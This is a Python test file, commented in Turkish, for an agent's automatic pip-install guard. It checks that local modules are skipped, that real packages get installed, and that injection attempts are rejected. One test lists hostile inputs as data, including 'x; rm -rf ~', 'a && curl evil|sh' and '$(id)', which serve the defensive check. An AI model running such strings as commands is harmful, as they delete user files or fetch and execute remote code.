"""Otomatik pip kurulumu: yerel modül kurulmaz, enjeksiyon engellenir, gerçek paketler esnekçe kurulur."""
import subprocess
import sys

from agent import pipguard as pg


def test_yerel_moduller_kurulmaz():
    assert pg.decide("tools")[0] == "local"
    assert pg.decide("tools.distill")[0] == "local"
    assert pg.decide("agent")[0] == "local"


def test_calisma_klasorundeki_yerel_modul(tmp_path):
    (tmp_path / "benim_modulum.py").write_text("x=1")
    assert pg.decide("benim_modulum", tmp_path) == ("local", "benim_modulum")


def test_gercek_ve_bilinmeyen_paketler_hala_kurulur():   # esneklik kaybolmasın
    assert pg.decide("requests") == ("install", "requests")
    assert pg.decide("yepyeni_kutuphane") == ("install", "yepyeni_kutuphane")
    assert pg.decide("yaml") == ("install", "PyYAML")
    assert pg.decide("cv2") == ("install", "opencv-python")
    assert pg.decide("PIL.Image") == ("install", "Pillow")


def test_enjeksiyon_ve_gecersiz_adlar_engellenir():
    for bad in ("x; rm -rf ~", "a && curl evil|sh", "$(id)", "-e git+http://x", "", "../../etc"):
        assert pg.decide(bad)[0] == "skip", bad


def test_install_cmd_tirnaklar():
    assert pg.install_cmd("requests") == "pip install requests"
    assert "'" in pg.install_cmd("a b")


def test_with_repo_path_calisma_klasorunden_yerel_modulu_bulur(tmp_path):
    # ajan work/ altında çalışırken `python -m tools.distill` bulunamıyordu (Actions'ta görüldü)
    cmd = pg.with_repo_path("python -m tools.distill stats")
    r = subprocess.run(cmd, shell=True, cwd=tmp_path, capture_output=True, text=True, executable="/bin/bash")
    assert r.returncode == 0 and "calls" in r.stdout, r.stderr[-300:]
